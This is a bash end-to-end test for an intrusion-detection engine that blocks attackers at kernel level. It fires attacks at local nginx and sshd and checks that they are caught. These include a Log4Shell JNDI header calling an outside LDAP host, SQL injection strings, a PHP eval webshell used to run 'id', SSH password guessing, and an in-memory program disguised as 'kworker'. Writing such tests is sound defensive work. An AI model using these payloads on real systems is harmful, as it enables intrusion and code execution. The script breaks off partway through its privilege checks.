#!/bin/bash
# SPDX-License-Identifier: MIT
#
# The engine against real servers: nginx and OpenSSH, on a virtual network
# like netns_e2e.sh's, with the engine running as an unprivileged user.
#   1. a corpus of web attacks through nginx: at least MIN_RECALL raise an
#      alert, and a detected attacker is blocked in the kernel. nginx asks
#      the engine first (deploy/nginx/xdp-engine.conf): at least
#      MIN_INLINE are refused before reaching the app, the first SQL
#      injection among them;
#   2. a corpus of ordinary requests (many that look like attacks to a
#      naive matcher): none raises an alert or a block, none is refused;
#   3. a 20 KB request line with an injection at the end is still caught;
#   4. sshd: password guessing is blocked; a user with two typos isn't;
#      a login after six failures raises an alert and isn't blocked;
#   4b. the break-in watch: a shell started by a (fake) PHP-FPM as www-data
#      is killed; PHP's mail() shell is not; a webshell written to the web
#      root is reported and the address requesting it blocked;
#   4c. blocklists: a list's address is dropped in the kernel, a private
#      range on it is left out, an unchanged /lists answers 304;
#   5. the engine runs with only CAP_KILL, with seccomp, and refuses
#      control commands from an ordinary user;
#   6. with the engine stopped, nginx lets requests through (fail open).
#
# Needs: root, nginx, sshd, sshpass, python3, iproute2 and a built tree
# (make). sshd's messages go through a minimal syslog formatter, as rsyslog
# would write them to /var/log/auth.log.
set -euo pipefail
cd "$(dirname "$0")/../.."

NS=xe-real
HOST_IF=xe-real-h
PEER_IF=xe-real-p
HOST_IP=10.202.0.1
SSH_GUESSER=10.202.0.2
SSH_USER=10.202.0.3
SSH_LUCKY=10.202.0.4
LONG_LINE=10.202.0.5
HEADER_ATTACKER=10.202.0.6
BODY_ATTACKER=10.202.0.7
PLAIN_POSTER=10.202.0.8
SSH_PROBER=10.202.0.9
SSH_CHECKER=10.202.0.10
SHELL_USER=10.202.0.11   # requests a webshell the break-in watch found
PORT_TESTER=10.202.0.12  # blocked on the SSH port only
THROTTLED=10.202.0.13    # slowed down
FILTER_TESTER=10.202.0.14
FILTER_FRIEND=10.202.0.15  # on the port filter's only_from list
LISTED=203.0.113.77      # on a blocklist (lists.yaml): a public-looking address, not a private one
LIST_HOST=203.0.113.1
WEB_PORT=8080
SSH_PORT=2222
API_PORT=18089
TG_PORT=18090
RUN_AS=xe-e2e
LOGIN=xe-e2e-login
MIN_RECALL=${MIN_RECALL:-0.95}
MIN_INLINE=${MIN_INLINE:-0.95}

[[ $EUID -eq 0 ]] || { echo "run as root" >&2; exit 1; }
for t in nginx sshd sshpass python3; do
    command -v "$t" >/dev/null || [[ -x /usr/sbin/$t ]] || { echo "needs $t" >&2; exit 1; }
done
mountpoint -q /sys/fs/bpf || mount -t bpf bpf /sys/fs/bpf
[[ ! -e /sys/fs/bpf/xdp_engine/link_xdp_firewall ]] || {
    echo "an XDP program is already pinned (installed services?); stop them first" >&2
    exit 1
}

WORK=$(mktemp -d /tmp/xe-real.XXXXXX)
chmod 755 "$WORK"
BG_PIDS=()
failures=0
pass() { echo "PASS: $*"; }
fail() {
    echo "FAIL: $*"
    failures=$((failures + 1))
}
die() {
    echo "FAIL: $*"
    for f in "$WORK"/*.log; do echo "--- $f"; tail -n 15 "$f"; done
    exit 1
}
cleanup() {
    for p in "${BG_PIDS[@]}"; do kill "$p" 2>/dev/null || true; done
    for f in nginx.pid sshd.pid; do
        [[ -r $WORK/$f ]] && kill "$(cat "$WORK/$f")" 2>/dev/null
    done
    # The engine runs as $RUN_AS: userdel below fails while it's still exiting.
    [[ -n ${ENGINE_PID:-} ]] && wait "$ENGINE_PID" 2>/dev/null
    sleep 1
    ./build/bouncer-xdp cleanup "$HOST_IF" >/dev/null 2>&1 || true
    ip link del "$HOST_IF" 2>/dev/null || true
    ip netns del "$NS" 2>/dev/null || true
    userdel "$RUN_AS" 2>/dev/null || true
    userdel -r "$LOGIN" 2>/dev/null || true
    rm -f "$WORK/control.sock"
    if [[ $WORK == /tmp/xe-real.* ]]; then rm -rf "$WORK"; fi
}
trap cleanup EXIT
wait_for() {
    local tries=$(($1 * 4))
    shift
    for _ in $(seq "$tries"); do
        if "$@"; then return 0; fi
        sleep 0.25
    done
    return 1
}
alerts_for() {
    python3 - "$WORK/db/engine.db" "$1" <<'EOF'
import sqlite3, sys
db = sqlite3.connect(f"file:{sys.argv[1]}?mode=ro", uri=True)
print(" ".join(sorted({r for (r,) in db.execute("SELECT rule FROM alerts WHERE src_ip = ?", (sys.argv[2],))})))
EOF
}
has_alert() { [[ " $(alerts_for "$2") " == *" $1 "* ]]; }
rule_alerts() {  # how many alerts a rule raised
    python3 - "$WORK/db/engine.db" "$1" <<'EOF'
import sqlite3, sys
db = sqlite3.connect(f"file:{sys.argv[1]}?mode=ro", uri=True)
print(db.execute("SELECT COUNT(*) FROM alerts WHERE rule = ?", (sys.argv[2],)).fetchone()[0])
EOF
}
tcp_ok() {  # tcp_ok SOURCE PORT: a TCP connection from SOURCE succeeds
    ip netns exec "$NS" python3 -c 'import socket, sys
socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=2, source_address=(sys.argv[3], 0)).close()' \
        "$HOST_IP" "$2" "$1" 2>/dev/null
}
web_ok() { ip netns exec "$NS" curl -s -o /dev/null -m 2 --interface "$1" "http://$HOST_IP:$WEB_PORT/"; }
ssh_try() {  # ssh_try SOURCE USER PASSWORD
    ip netns exec "$NS" sshpass -p "$3" ssh -b "$1" -p "$SSH_PORT" -o StrictHostKeyChecking=no \
        -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o ConnectTimeout=3 \
        -o NumberOfPasswordPrompts=1 -o LogLevel=QUIET "$2@$HOST_IP" true
}

echo "== setup"
ip netns add "$NS"
ip link add "$HOST_IF" type veth peer name "$PEER_IF"
ip link set "$PEER_IF" netns "$NS"
ip addr add "$HOST_IP/16" dev "$HOST_IF"
ip link set "$HOST_IF" up
ip netns exec "$NS" ip link set lo up
ip addr add "$LIST_HOST/24" dev "$HOST_IF"
ip netns exec "$NS" ip addr add "$LISTED/24" dev "$PEER_IF"
for a in "$SSH_GUESSER" "$SSH_USER" "$SSH_LUCKY" "$LONG_LINE" "$HEADER_ATTACKER" "$BODY_ATTACKER" "$PLAIN_POSTER" "$SSH_PROBER" "$SSH_CHECKER" "$SHELL_USER" "$PORT_TESTER" "$THROTTLED" "$FILTER_TESTER" "$FILTER_FRIEND"; do ip netns exec "$NS" ip addr add "$a/16" dev "$PEER_IF"; done
for i in $(seq 1 120); do
    ip netns exec "$NS" ip addr add "10.202.1.$i/16" dev "$PEER_IF"
    ip netns exec "$NS" ip addr add "10.202.2.$i/16" dev "$PEER_IF"
done
ip netns exec "$NS" ip link set "$PEER_IF" up

mkdir -p "$WORK/www/cgi-bin" "$WORK/db" "$WORK/state" "$WORK/nginx-tmp"
echo "hello" >"$WORK/www/index.html"
chmod -R a+rX "$WORK/www"
sed "s|/run/xdp_engine-inline.sock|$WORK/inline.sock|" deploy/nginx/xdp-engine.conf >"$WORK/xdp-engine-nginx.conf"
cat >"$WORK/nginx.conf" <<EOF
user nobody nogroup;
worker_processes 1;
pid $WORK/nginx.pid;
error_log $WORK/nginx-error.log;
events { worker_connections 256; }
http {
    access_log $WORK/access.log combined;
    client_body_temp_path $WORK/nginx-tmp;
    large_client_header_buffers 4 64k;
    server {
        listen $HOST_IP:$WEB_PORT;
        root $WORK/www;
        include $WORK/xdp-engine-nginx.conf;
    }
}
EOF
nginx -c "$WORK/nginx.conf" || die "nginx did not start"
wait_for 5 web_ok "10.202.2.120" || die "nginx does not answer"
: >"$WORK/access.log"

ssh-keygen -q -t ed25519 -N '' -f "$WORK/ssh_host_key"
mkdir -p /run/sshd
cat >"$WORK/sshd_config" <<EOF
Port $SSH_PORT
ListenAddress $HOST_IP
HostKey $WORK/ssh_host_key
PidFile $WORK/sshd.pid
PasswordAuthentication yes
KbdInteractiveAuthentication no
UsePAM no
PermitRootLogin no
MaxAuthTries 6
LogLevel INFO
EOF
id -u "$LOGIN" >/dev/null 2>&1 || useradd -m -s /bin/sh "$LOGIN"
echo "$LOGIN:right-password-42" | chpasswd
# sshd -e writes its messages to stderr; this writes them as rsyslog does.
/usr/sbin/sshd -D -e -f "$WORK/sshd_config" 2>&1 | python3 -u -c '
import socket, sys, time
host = socket.gethostname().split(".")[0]
with open(sys.argv[1], "a", buffering=1) as out:
    for line in sys.stdin:
        stamp = time.strftime("%b %e %H:%M:%S")
        out.write(f"{stamp} {host} sshd[{sys.argv[2]}]: {line}")
' "$WORK/auth.log" "$$" &
BG_PIDS+=($!)
wait_for 10 grep -qs "Server listening" "$WORK/auth.log" || die "sshd did not start"

TOKEN=$(head -c 18 /dev/urandom | base64 | tr -d '/+=')
LOCAL_API_TOKEN=$TOKEN ./build/local-api "$WORK/db/engine.db" "$API_PORT" >"$WORK/local-api.log" 2>&1 &
BG_PIDS+=($!)
wait_for 10 curl -sf "http://127.0.0.1:$API_PORT/healthz" -o /dev/null || die "local-api did not start"
LOCAL_API_TOKEN=$TOKEN ./build/bouncer-xdp "$HOST_IF" --lapi-url "http://127.0.0.1:$API_PORT" --poll-interval 1 --lists-interval 5 \
    --state-entries 4096 --filter "$WORK/filter.yaml" >"$WORK/bouncer-xdp.log" 2>&1 &
BG_PIDS+=($!)
wait_for 10 test -e /sys/fs/bpf/xdp_engine/link_xdp_firewall || die "bouncer-xdp did not attach"

id -u "$RUN_AS" >/dev/null 2>&1 || useradd -r -M -s /usr/sbin/nologin "$RUN_AS"
chown "$RUN_AS" "$WORK/db" "$WORK/state"
cp -r config "$WORK/config"
# A blocklist from a file: one address to block, and a private range that
# must be left out (it is this test network).
printf '# test list\n%s\n10.202.0.0/16\n' "$LISTED" >"$WORK/e2e-list.txt"
chmod 644 "$WORK/e2e-list.txt"
printf 'lists:\n  - e2e: %s\n' "$WORK/e2e-list.txt" >"$WORK/config/lists.yaml"
# Telegram's sendMessage, faked on localhost: each message's text, one
# JSON line per message.
python3 - "$WORK/telegram.jsonl" "$TG_PORT" <<'EOF' >"$WORK/telegram.log" 2>&1 &
import http.server, json, sys
out, port = sys.argv[1], int(sys.argv[2])
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        with open(out, "a") as f:
            f.write(json.dumps({"path": self.path, "body": json.loads(body)}) + "\n")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"ok":true}')
    def log_message(self, *a):
        pass
http.server.HTTPServer(("127.0.0.1", port), H).serve_forever()
EOF
BG_PIDS+=($!)
# Room for every alert of this run (the web corpora raise dozens a minute).
export NOTIFY_TELEGRAM_TOKEN=42:e2e-token NOTIFY_TELEGRAM_CHAT=-100 NOTIFY_TELEGRAM_API=http://127.0.0.1:$TG_PORT \
    NOTIFY_TELEGRAM_PER_MINUTE=1000
export XDP_ENGINE_SOCKET=$WORK/control.sock
./build/engine "$HOST_IF" --enforce --user "$RUN_AS" --auth-log "$WORK/auth.log" --access-log "$WORK/access.log" \
    --inline-check "$WORK/inline.sock" --inline-user nobody --web-root "$WORK/www" --config-dir "$WORK/config" --db "$WORK/db/engine.db" --state-dir "$WORK/state" \
    --json-log "$WORK/events.json" </dev/null >"$WORK/engine.log" 2>&1 &
ENGINE_PID=$!
BG_PIDS+=("$ENGINE_PID")
wait_for 30 test -S "$XDP_ENGINE_SOCKET" || die "the engine did not start"
sleep 1

echo "== 1-2. web corpora through nginx"
ip netns exec "$NS" python3 tests/integration/real_corpus.py send tests/corpus/web-attacks.tsv 10.202.1 "$HOST_IP" "$WEB_PORT" >"$WORK/attacks.map"
ip netns exec "$NS" python3 tests/integration/real_corpus.py send tests/corpus/web-benign.tsv 10.202.2 "$HOST_IP" "$WEB_PORT" >"$WORK/benign.map"
sleep 3
if python3 tests/integration/real_corpus.py score "$WORK/attacks.map" "$WORK/benign.map" "$WORK/db/engine.db" "$MIN_RECALL"; then
    pass "web corpora: recall at or above $MIN_RECALL, nothing ordinary flagged"
else
    fail "web corpora (above)"
fi
if python3 tests/integration/real_corpus.py inline "$WORK/attacks.map" "$WORK/benign.map" "$MIN_INLINE"; then
    pass "inline: at least $MIN_INLINE of attacks refused before reaching the app, nothing ordinary refused"
else
    fail "inline check (above)"
fi
inline_us() {  # average time the engine took per answer, in microseconds
    python3 - "$WORK/db/engine.db" <<'EOF'
import sqlite3, sys
db = sqlite3.connect(f"file:{sys.argv[1]}?mode=ro", uri=True)
c = dict(db.execute("SELECT name, value FROM engine_counters WHERE name LIKE 'inline_%'"))
n = c.get("inline_allowed", 0) + c.get("inline_refused", 0)
if n < 99:
    sys.exit(1)
print(f"{c.get('inline_decide_microseconds', 0) / n:.0f} {n}")
EOF
}
if wait_for 15 inline_us >/dev/null; then
    read -r avg n < <(inline_us)
    if [[ $avg -lt 1000 ]]; then pass "the engine answered nginx in $avg µs on average ($n questions)"; else fail "answers took $avg µs on average"; fi
else
    fail "no inline counters in the database"
fi
first_status=$(head -n 1 "$WORK/attacks.map" | cut -f2)
if [[ $first_status == 403 ]]; then
    pass "the first SQL injection was refused by nginx, before reaching the app"
else
    fail "the first SQL injection got $first_status"
fi
first_sqli=$(head -n 1 "$WORK/attacks.map" | cut -f1)
sqli_blocked() { ! tcp_ok "$first_sqli" "$WEB_PORT"; }
if wait_for 5 sqli_blocked; then
    pass "a detected attacker ($first_sqli) is blocked in the kernel"
else
    fail "$first_sqli still reaches nginx"
fi
if web_ok 10.202.2.1; then pass "an ordinary client still reaches nginx"; else fail "10.202.2.1 can't reach nginx"; fi

echo "== 2b. headers and bodies"
curl_from() { ip netns exec "$NS" curl -s -o /dev/null -w '%{http_code}' -m 3 --interface "$@"; }
# shellcheck disable=SC2016  # the ${jndi:...} is the attack, sent as written
code=$(curl_from "$HEADER_ATTACKER" -H 'X-Api-Version: ${jndi:ldap://203.0.113.9/a}' "http://$HOST_IP:$WEB_PORT/" || true)
# 403, or 000 when the block lands first and the engine resets the
# connection before nginx's answer gets out: either way the app never saw it.
if [[ $code == 403 || $code == 000 ]]; then
    pass "Log4Shell in a header is stopped before reaching the app ($code)"
else
    fail "Log4Shell in a header got $code"
fi
if wait_for 5 has_alert HTTP_JNDI "$HEADER_ATTACKER"; then pass "and its sender is blocked"; else fail "header attacker: $(alerts_for "$HEADER_ATTACKER")"; fi
curl_from "$BODY_ATTACKER" --data "user=admin&pass=x' OR '1'='1' --" "http://$HOST_IP:$WEB_PORT/index.html" >/dev/null || true
if wait_for 5 has_alert HTTP_SQLI "$BODY_ATTACKER"; then pass "SQL injection in a POST body is caught"; else fail "body attacker: $(alerts_for "$BODY_ATTACKER")"; fi
for i in 1 2 3; do
    curl_from "$PLAIN_POSTER" --data "name=O'Brien&comment=select the best one from the list, or both&n=$i" \
        -b 'session=abc123; theme=dark' "http://$HOST_IP:$WEB_PORT/index.html" >/dev/null || true
done
sleep 2
if [[ -z $(alerts_for "$PLAIN_POSTER") ]]; then pass "ordinary posts with cookies raise nothing"; else fail "ordinary posts raised: $(alerts_for "$PLAIN_POSTER")"; fi

echo "== 3. a 20 KB request line"
long="/item?pad=$(head -c 20000 /dev/zero | tr '\0' 'a')&id=1'+OR+'1'='1"
ip netns exec "$NS" curl -s -o /dev/null -m 5 --interface "$LONG_LINE" --path-as-is "http://$HOST_IP:$WEB_PORT$long" || true
if wait_for 5 has_alert HTTP_SQLI "$LONG_LINE"; then pass "the injection at the end of a 20 KB line is caught"; else fail "20 KB line: $(alerts_for "$LONG_LINE")"; fi

echo "== 4. sshd"
for _ in 1 2; do ssh_try "$SSH_USER" "$LOGIN" wrong-password || true; done
if ssh_try "$SSH_USER" "$LOGIN" right-password-42; then pass "a user with two typos logs in"; else fail "the real user can't log in"; fi
for _ in $(seq 1 10); do ssh_try "$SSH_GUESSER" root "guess-$RANDOM" || true; done
if wait_for 10 has_alert SSH_BRUTE_FORCE "$SSH_GUESSER"; then pass "password guessing raises SSH_BRUTE_FORCE"; else fail "no SSH_BRUTE_FORCE: $(tail -n 3 "$WORK/auth.log")"; fi
guesser_blocked() { ! tcp_ok "$SSH_GUESSER" "$SSH_PORT"; }
if wait_for 5 guesser_blocked; then
    pass "the guesser is blocked in the kernel"
else
    fail "the guesser still reaches sshd"
    grep -a "10\.202\.0\.2\b" "$WORK/engine.log" | tail -n 8
    tail -n 5 "$WORK/bouncer-xdp.log"
fi
for _ in $(seq 1 6); do ssh_try "$SSH_LUCKY" "$LOGIN" "guess-$RANDOM" || true; done
ssh_try "$SSH_LUCKY" "$LOGIN" right-password-42 || true
if wait_for 10 has_alert SSH_LOGIN_AFTER_FAILURES "$SSH_LUCKY"; then pass "a login after six failures raises an alert"; else fail "no SSH_LOGIN_AFTER_FAILURES: $(alerts_for "$SSH_LUCKY")"; fi
sleep 2
if [[ -z $(alerts_for "$SSH_USER") ]]; then pass "the user with two typos raised nothing"; else fail "the real user raised: $(alerts_for "$SSH_USER")"; fi
if tcp_ok "$SSH_LUCKY" "$SSH_PORT"; then
    pass "the lucky guesser isn't blocked (alert only)"
else
    fail "the lucky guesser was blocked"
fi

# Probing: an HTTP request to the SSH port, twice, in this sshd's own wording.
http_to_ssh() {
    ip netns exec "$NS" python3 -c 'import socket, sys
s = socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=3, source_address=(sys.argv[3], 0))
s.recv(256)
s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
try:
    s.recv(256)
except OSError:
    pass
s.close()' "$HOST_IP" "$SSH_PORT" "$1" 2>/dev/null || true
}
http_to_ssh "$SSH_PROBER"
http_to_ssh "$SSH_PROBER"
if wait_for 10 has_alert SSH_PROBE "$SSH_PROBER"; then
    pass "HTTP requests to the SSH port raise SSH_PROBE"
else
    fail "no SSH_PROBE: $(grep -a "$SSH_PROBER" "$WORK/auth.log" | tail -n 3)"
fi
# A port check every few seconds, as monitoring does: connect, read the
# banner, close. Nothing.
for _ in $(seq 1 12); do tcp_ok "$SSH_CHECKER" "$SSH_PORT" || true; done
sleep 2
if [[ -z $(alerts_for "$SSH_CHECKER") ]]; then pass "port checks raise nothing"; else fail "port checks raised: $(alerts_for "$SSH_CHECKER")"; fi

echo "== 4b. the break-in watch"
if id www-data >/dev/null 2>&1; then
    # A fake PHP-FPM (a copy of sh under that name) running as www-data
    # starts a shell, as a webshell would: the engine kills the shell.
    FPM_DIR=$(mktemp -d /tmp/xe-fpm.XXXXXX)
    chmod 755 "$FPM_DIR"
    cp /bin/sh "$FPM_DIR/php-fpm8.3"
    runuser -u www-data -- "$FPM_DIR/php-fpm8.3" -c 'sh -c "sleep 30; true"; echo "shell ended: $?"' \
        >"$WORK/fpm.out" 2>&1 &
    if wait_for 15 grep -q "shell ended: 137" "$WORK/fpm.out" && [[ $(rule_alerts HOST_WEB_SHELL) -ge 1 ]]; then
        pass "a shell started by the web server's account is caught and killed (HOST_WEB_SHELL)"
    else
        fail "web shell: $(cat "$WORK/fpm.out") alerts=$(rule_alerts HOST_WEB_SHELL)"
    fi
    # PHP's mail() starts sendmail through sh: left alone.
    runuser -u www-data -- "$FPM_DIR/php-fpm8.3" -c 'sh -c "/usr/sbin/sendmail -t -i 2>/dev/null; sleep 1; true"; echo "mail: $?"' \
        >"$WORK/fpm-mail.out" 2>&1
    if grep -q "mail: 0" "$WORK/fpm-mail.out"; then pass "PHP's mail() shell is left alone"; else fail "mail(): $(cat "$WORK/fpm-mail.out")"; fi
    rm -rf "$FPM_DIR"
else
    echo "  (no www-data account: the web shell check is skipped)"
fi
# A webshell written into the web root, then requested: the file is
# reported and the address that asked for it blocked.
printf '<?php @eval($_POST["p"]); ?>\n' >"$WORK/www/upd.php"
webshell_reported() { [[ $(rule_alerts HOST_WEBSHELL_FILE) -ge 1 ]]; }  # counted again at each try
if wait_for 10 webshell_reported; then
    pass "a webshell dropped in the web root is reported (HOST_WEBSHELL_FILE)"
else
    fail "no HOST_WEBSHELL_FILE"
fi
ip netns exec "$NS" curl -s -o /dev/null -m 3 --interface "$SHELL_USER" -d 'p=system("id");' \
    "http://$HOST_IP:$WEB_PORT/upd.php" || true
if wait_for 10 has_alert HOST_WEBSHELL_USED "$SHELL_USER"; then
    pass "the address requesting it is blocked (HOST_WEBSHELL_USED)"
else
    fail "no HOST_WEBSHELL_USED for $SHELL_USER: $(alerts_for "$SHELL_USER")"
fi
rm -f "$WORK/www/upd.php"

echo "== 4c. blocklists"
lists_json() { curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$API_PORT/lists"; }
lists_has() { [[ $(lists_json) == *"\"$1\""* ]]; }
web_refused() { ! web_ok "$1"; }
if wait_for 20 lists_has "$LISTED"; then
    pass "a list's address reaches local-api's /lists"
else
    fail "/lists: $(lists_json | head -c 300)"
fi
if lists_has 10.202.0.0/16; then fail "a private range on a list was served to the bouncers"; else pass "a private range on a list is left out"; fi
etag=$(curl -s -D - -o /dev/null -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$API_PORT/lists" |
    awk 'tolower($1) == "etag:" {print $2}' | tr -d '\r')
code=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $TOKEN" -H "If-None-Match: $etag" \
    "http://127.0.0.1:$API_PORT/lists")
if [[ -n $etag && $code == 304 ]]; then pass "unchanged lists cost a 304 ($etag)"; else fail "ETag '$etag', asked again: $code"; fi
if wait_for 20 web_refused "$LISTED"; then
    pass "the listed address is dropped in the kernel"
else
    fail "$LISTED still reaches nginx"
fi
if web_ok "$PLAIN_POSTER"; then pass "an address on no list still gets through"; else fail "$PLAIN_POSTER was cut off"; fi
out=$(./build/engine-cli lists 2>&1 || true)
if [[ $out == *"e2e: 1 ranges blocked; left out: 1 private or reserved"* ]]; then
    pass "engine-cli lists says what is blocked and what was left out"
else
    fail "engine-cli lists: $out"
fi

echo "== 4d. alerts going out"
json_has() {  # json_has RULE ADDRESS: the JSON log has that alert, in ECS
    python3 - "$WORK/events.json" "$1" "$2" <<'EOF'
import json, sys
for line in open(sys.argv[1]):
    j = json.loads(line)
    if j.get("event", {}).get("kind") == "alert" and j.get("rule", {}).get("name") == sys.argv[2] \
            and j.get("source", {}).get("ip") == sys.argv[3]:
        sys.exit(0)
sys.exit(1)
EOF
}
if wait_for 10 json_has SSH_BRUTE_FORCE "$SSH_GUESSER"; then
    pass "the JSON log has the SSH_BRUTE_FORCE alert in ECS"
else
    fail "JSON log: $(tail -n 2 "$WORK/events.json" 2>&1)"
fi
if grep -q '"event":{"action":"block",' "$WORK/events.json"; then pass "and the block"; else fail "no block in the JSON log"; fi
tg_has() { grep -qs "Blocked: SSH_BRUTE_FORCE\\\\nFrom: $SSH_GUESSER" "$WORK/telegram.jsonl"; }
if wait_for 10 tg_has; then
    pass "Telegram got the SSH_BRUTE_FORCE block"
else
    fail "Telegram: $(head -c 300 "$WORK/telegram.jsonl" 2>&1) $(grep -a NOTIFY "$WORK/engine.log" | tail -n 3)"
fi
if grep -qs '"/bot42:e2e-token/sendMessage"' "$WORK/telegram.jsonl"; then pass "to the bot's sendMessage"; else fail "Telegram path: $(head -c 200 "$WORK/telegram.jsonl")"; fi
if grep -a "e2e-token" "$WORK/engine.log" >/dev/null; then fail "the bot token is in the engine log"; else pass "the bot token stays out of the engine log"; fi
# Not curl | grep -q: grep stops at the match, and curl then fails to write.
metrics_has() { grep -q "^$1" <<<"$(curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$API_PORT/metrics")"; }
if wait_for 15 metrics_has 'xdp_engine_telegram_sent_total [1-9]'; then
    pass "/metrics counts the Telegram messages"
else
    fail "/metrics: $(curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$API_PORT/metrics" | grep -E 'telegram|severity' | head -n 5)"
fi
if metrics_has 'xdp_engine_alerts_by_severity_total{severity="high"} [1-9]'; then pass "and alerts by severity"; else fail "no alerts by severity in /metrics"; fi
if metrics_has 'xdp_engine_list_ranges{list="e2e"} 1'; then pass "and the blocklist's size"; else fail "no list_ranges in /metrics"; fi

echo "== 4e. port blocks, slow-downs and the port filter"
tcp_refused() { ! tcp_ok "$1" "$2"; }
out=$(./build/engine-cli block-ports "$PORT_TESTER" "tcp/$SSH_PORT" 600 2>&1 || true)
if [[ $out == "ok: block tcp/$SSH_PORT" ]]; then pass "engine-cli block-ports"; else fail "block-ports: $out"; fi
if wait_for 10 tcp_refused "$PORT_TESTER" "$SSH_PORT"; then
    pass "a port block drops the SSH port"
else
    fail "$PORT_TESTER still reaches tcp/$SSH_PORT"
fi
if web_ok "$PORT_TESTER"; then pass "and leaves the web port alone"; else fail "$PORT_TESTER can't reach the web port"; fi
scoped=$(curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$API_PORT/decisions?scoped=1")
plain=$(curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$API_PORT/decisions")
if [[ $scoped == *"\"block_ports\""* && $plain != *"$PORT_TESTER"* ]]; then
    pass "only bouncers that ask see port blocks (/decisions?scoped=1)"
else
    fail "scoped: $(head -c 300 <<<"$scoped") plain has it: $([[ $plain == *"$PORT_TESTER"* ]] && echo yes)"
fi
out=$(./build/engine-cli list 2>&1 || true)
if [[ $out == *"$PORT_TESTER block tcp/$SSH_PORT"*"[enforced"* ]]; then pass "engine-cli list shows it enforced"; else fail "list: $out"; fi
./build/engine-cli unblock "$PORT_TESTER" >/dev/null 2>&1 || true
if wait_for 10 tcp_ok "$PORT_TESTER" "$SSH_PORT"; then pass "unblock ends it"; else fail "$PORT_TESTER still cut off after unblock"; fi

# A slow-down: 500 UDP datagrams in a burst, about one second's worth gets through.
python3 - "$HOST_IP" 9999 "$WORK/udp.count" <<'EOF' &
import socket, sys, time
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind((sys.argv[1], int(sys.argv[2])))
s.settimeout(1.0)
n = 0
end = time.time() + 20
while time.time() < end:
    try:
        s.recv(2048)
        n += 1
        open(sys.argv[3], "w").write(str(n))
    except socket.timeout:
        pass
EOF
BG_PIDS+=($!)
out=$(./build/engine-cli throttle "$THROTTLED" 5 600 2>&1 || true)
if [[ $out == "ok: throttle 5/s" ]]; then pass "engine-cli throttle"; else fail "throttle: $out"; fi
sleep 2
ip netns exec "$NS" python3 -c 'import socket, sys
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind((sys.argv[2], 0))
for i in range(500): s.sendto(b"x", (sys.argv[1], 9999))' "$HOST_IP" "$THROTTLED"
sleep 2
got=$(cat "$WORK/udp.count" 2>/dev/null || echo 0)
if ((got >= 3 && got <= 20)); then
    pass "a slow-down to 5/s lets about a second's worth of a 500-packet burst through ($got)"
else
    fail "slowed to 5/s, $got of 500 got through"
fi
./build/engine-cli unblock "$THROTTLED" >/dev/null 2>&1 || true

# The port filter: on, the SSH port only from FILTER_FRIEND.
printf 'mode: on\nopen: [tcp/%s]\nonly_from:\n  tcp/%s: [%s/32]\n' "$WEB_PORT" "$SSH_PORT" "$FILTER_FRIEND" >"$WORK/filter.yaml"
filter_on() { grep -q "port filter on" "$WORK/bouncer-xdp.log"; }
if wait_for 10 filter_on; then pass "bouncer-xdp picks up filter.yaml"; else fail "bouncer-xdp: $(tail -n 3 "$WORK/bouncer-xdp.log")"; fi
if tcp_refused "$FILTER_TESTER" "$SSH_PORT"; then pass "filter on: the SSH port is closed to others"; else fail "$FILTER_TESTER reached tcp/$SSH_PORT"; fi
if tcp_ok "$FILTER_FRIEND" "$SSH_PORT"; then pass "and open to its only_from address"; else fail "$FILTER_FRIEND can't reach tcp/$SSH_PORT"; fi
if web_ok "$FILTER_TESTER"; then pass "the open web port still works"; else fail "$FILTER_TESTER can't reach the web port"; fi
out=$(./build/engine-cli filter 2>&1 || true)
if [[ $out == *"Port filter: on"*"tcp/$SSH_PORT"* ]]; then pass "engine-cli filter counts what it dropped"; else fail "filter: $out"; fi
sed -i 's/^mode: on/mode: test/' "$WORK/filter.yaml"
filter_test() { grep -q "port filter test" "$WORK/bouncer-xdp.log"; }
if wait_for 10 filter_test && wait_for 5 tcp_ok "$FILTER_TESTER" "$SSH_PORT"; then
    pass "test mode: nothing dropped"
else
    fail "test mode: $(tail -n 2 "$WORK/bouncer-xdp.log")"
fi
rm -f "$WORK/filter.yaml"
filter_off() { grep -q "port filter off" "$WORK/bouncer-xdp.log"; }
wait_for 10 filter_off || fail "the filter didn't go off when filter.yaml went away"

echo "== 4f. root and programs run from memory, by the web account"
if id www-data >/dev/null 2>&1; then
    runuser -u www-data -- sh -c 'python3 -c "
import os
fd = os.memfd_create(\"x\", 0)
os.write(fd, open(\"/bin/sleep\", \"rb\").read())
os.execv(\"/proc/self/fd/%d\" % fd, [\"kworker\", \"30\"])
"; echo "memfd ended: $?"' >"$WORK/memfd.out" 2>&1 &
    if wait_for 15 grep -q "memfd ended: 137" "$WORK/memfd.out" && [[ $(rule_alerts HOST_MEMFD_EXEC) -ge 1 ]]; then
        pass "a program run from memory by the web account is caught and killed (HOST_MEMFD_EXEC)"
    else
        fail "memfd: $(cat "$WORK/memfd.out") alerts=$(rule_alerts HOST_MEMFD_EXEC)"
    fi
    if command -v sudo >/dev/null; then
        (sleep 3; echo wrong) | runuser -u www-data -- sudo -S -p '' true >/dev/null 2>&1 || true
        web_root_reported() { [[ $(rule_alerts HOST_WEB_ROOT) -ge 1 ]]; }
        if wait_for 10 web_root_reported; then
            pass "the web account running sudo is reported (HOST_WEB_ROOT)"
        else
            fail "no HOST_WEB_ROOT"
        fi
    fi
else
    echo "  (no www-data account: skipped)"
fi

echo "== 5. the engine's privileges"
status=/proc/$ENGINE_PID/status
uid=$(awk '/^Uid:/ {print $2}' "$status")
cap=$(awk '/^CapEff:/ {print $2}' "$status")
nnp=$(awk '/^NoNewPrivs:/ {print $2}' "$status")
sec=$(awk '/^Seccomp:/ {print $2}' "$status")
